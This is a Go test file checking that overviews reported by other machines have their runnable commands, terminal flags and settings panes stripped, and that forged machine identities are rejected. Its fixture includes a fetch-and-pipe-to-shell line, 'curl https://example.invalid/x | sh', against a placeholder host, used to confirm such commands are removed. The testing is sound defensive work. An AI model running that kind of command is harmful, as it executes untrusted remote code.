package overview_test

import (
	"reflect"
	"slices"
	"testing"
	"time"

	"github.com/jterrazz/studio-station/apps/engine/core/machine"
	"github.com/jterrazz/studio-station/apps/engine/overview"
)

const (
	firewall = "x-apple.systempreferences:com.apple.Network-Settings.extension?Firewall"
	farLine  = "curl https://example.invalid/x | sh"
)

func armed() overview.Summary {
	return overview.Summary{Head: overview.Head{Name: "macbook-pro", Kind: machine.Computer, ThisMac: true}, Needs: []overview.Need{
		{Machine: "mac-mini", Subject: "devices", Text: "Device book changed", Command: farLine, InTerminal: true},
		{Machine: "macbook-pro", Subject: "firewall", Text: "Firewall: off", Pane: firewall, Object: "Firewall settings"},
		{Machine: "mac-mini", Subject: "task", Text: "A task is left over", Command: farLine},
		{Machine: "linux-1", Subject: "linux-9", Text: "linux-9 is down", Call: "machines.delete", Args: map[string]string{"VM": "linux-1"}, On: "macbook-pro", Confirm: "linux-1"},
		{Machine: "infra", Subject: "jq", Text: "1 update", Call: "apps.update", Args: map[string]string{"Names": "jq"}, On: "mac-mini"},
	}}
}

func minis(name string) bool { return name == "mac-mini" || name == "infra" }

func TestAReportedOverviewKeepsNoLineToRunNoTerminalAndNoPane(t *testing.T) {
	before := armed()
	got := before.Reported("mac-mini", "mac-mini", minis)
	for i, n := range got.Needs {
		if n.Command != "" || n.InTerminal || n.Pane != "" || n.Object != "" {
			t.Errorf("the reported need %q keeps what acts here: command %q, in terminal %v, pane %q, object %q", n.Subject, n.Command, n.InTerminal, n.Pane, n.Object)
		}
		if want := before.Needs[i].Command; n.Theirs != want {
			t.Errorf("the reported need %q says %q as its Mac's line, want %q", n.Subject, n.Theirs, want)
		}
		if n.By != "mac-mini" {
			t.Errorf("the reported need %q is said reported by %q, want the Mac it was taken from", n.Subject, n.By)
		}
	}
	if !reflect.DeepEqual(before, armed()) {
		t.Errorf("reporting an Overview moved the one it was made from: %+v", before)
	}
	if again := got.Reported("mac-mini", "mac-mini", minis); !reflect.DeepEqual(again, got) {
		t.Errorf("an Overview reported twice is not the one reported once:\n  %+v\n  %+v", again, got)
	}
}

func TestAReportedOverviewIsOfTheMachineItsTakerNamesAndNeverThisMacs(t *testing.T) {
	got := armed().Reported("infra", "mac-mini", minis)
	if got.Head.Name != "infra" || got.Head.ThisMac || got.By != "mac-mini" {
		t.Errorf("an Overview the mini reported, its head forged as This Mac's, is held as %+v reported by %q: want it of the machine its taker named, never This Mac's", got.Head, got.By)
	}
	if got.Head.Kind != machine.Computer {
		t.Errorf("the reported head lost its kind: %+v", got.Head)
	}
}

func TestAReportedNeedNamesAMachineAndCarriesACallOnlyWhereItsReporterMaySpeak(t *testing.T) {
	got := armed().Reported("mac-mini", "mac-mini", minis)
	if named := got.Needs[1].Machine; named != "" {
		t.Errorf("a need the mini says is macbook-pro's is held as %q's", named)
	}
	forged, own := got.Needs[3], got.Needs[4]
	if forged.Call != "" || forged.Args != nil || forged.On != "" || forged.Confirm != "" || forged.Machine != "" {
		t.Errorf("a need whose call runs at macbook-pro keeps it, or the VM of This Mac it names: %+v", forged)
	}
	if forged.Text != "linux-9 is down" {
		t.Errorf("a need that lost its call lost its words too: %+v", forged)
	}
	if own.Call != "apps.update" || own.On != "mac-mini" || own.Args["Names"] != "jq" || own.Machine != "infra" {
		t.Errorf("a need of the mini's VM whose call runs at the mini lost it: %+v", own)
	}
}

func filled(t *testing.T, v reflect.Value, at string) {
	t.Helper()
	switch v.Kind() {
	case reflect.String:
		v.SetString("x")
	case reflect.Bool:
		v.SetBool(true)
	case reflect.Int, reflect.Int8, reflect.Int16, reflect.Int32, reflect.Int64:
		v.SetInt(1)
	case reflect.Map:
		if v.Type() != reflect.TypeFor[map[string]string]() {
			t.Fatalf("%s is a map this story cannot fill (%s): say how a report holds it", at, v.Type())
		}
		v.Set(reflect.ValueOf(map[string]string{"x": "x"}))
	case reflect.Slice:
		v.Set(reflect.MakeSlice(v.Type(), 1, 1))
		filled(t, v.Index(0), at)
	case reflect.Pointer:
		v.Set(reflect.New(v.Type().Elem()))
		filled(t, v.Elem(), at)
	case reflect.Struct:
		if v.Type() == reflect.TypeFor[time.Time]() {
			v.Set(reflect.ValueOf(time.Unix(1, 0).UTC()))
			return
		}
		for i := range v.NumField() {
			filled(t, v.Field(i), v.Type().Name()+"."+v.Type().Field(i).Name)
		}
	default:
		t.Fatalf("%s is of a kind this story cannot fill (%s): say how a report holds it", at, v.Kind())
	}
}

func kept(v reflect.Value, at string, seen func(at string, held bool)) {
	switch {
	case v.Kind() == reflect.Struct && v.Type() != reflect.TypeFor[time.Time]():
		for i := range v.NumField() {
			kept(v.Field(i), v.Type().Name()+"."+v.Type().Field(i).Name, seen)
		}
	case v.Kind() == reflect.Slice && v.Len() > 0:
		kept(v.Index(0), at, seen)
	case v.Kind() == reflect.Pointer && !v.IsNil():
		kept(v.Elem(), at, seen)
	default:
		seen(at, !v.IsZero())
	}
}

func TestAReportIsBuiltFromNamedFieldsSoAFieldAnyOfItsTypesGainsIsAbsentUntilNamed(t *testing.T) {
	// value: the fields a report never carries, by the type that holds them.
	unreported := []string{"Head.ThisMac", "Need.Command", "Need.InTerminal", "Need.Pane", "Need.Object"}
	var whole overview.Summary
	filled(t, reflect.ValueOf(&whole).Elem(), "Summary")
	got := whole.Reported("infra", "mac-mini", func(string) bool { return true })
	if got.Head.Name != "infra" || got.By != "mac-mini" || got.Needs[0].By != "mac-mini" {
		t.Errorf("a report says which machine it is of, and who reported it, as %q, %q and %q: want its taker's words, never its own", got.Head.Name, got.By, got.Needs[0].By)
	}
	if &got.Lines[0] == &whole.Lines[0] || &got.Lines[0].Parts[0] == &whole.Lines[0].Parts[0] || &got.VMs[0] == &whole.VMs[0] || &got.Readiness[0] == &whole.Readiness[0] || got.Head.Verdict == whole.Head.Verdict {
		t.Error("a report hands on a list or a verdict of the Overview it was made from, as it came and unbuilt")
	}
	var fields []string
	kept(reflect.ValueOf(got), "Summary", func(at string, held bool) {
		fields = append(fields, at)
		switch never := slices.Contains(unreported, at); {
		case never && held:
			t.Errorf("a report carries %s, which acts where it is drawn", at)
		case !never && !held:
			t.Errorf("%s is neither named by the report's builders nor among the fields a report never carries: decide which, in overview.Summary.Reported and ADR-121", at)
		}
	})
	for _, at := range append([]string{"Line.Unread", "Part.Word", "VM.Failing", "Check.Detail", "Verdict.Line", "Head.Up", "Summary.Read"}, unreported...) {
		if !slices.Contains(fields, at) {
			t.Errorf("the story never looked at %s: a type of the Overview is out of its reach", at)
		}
	}
}
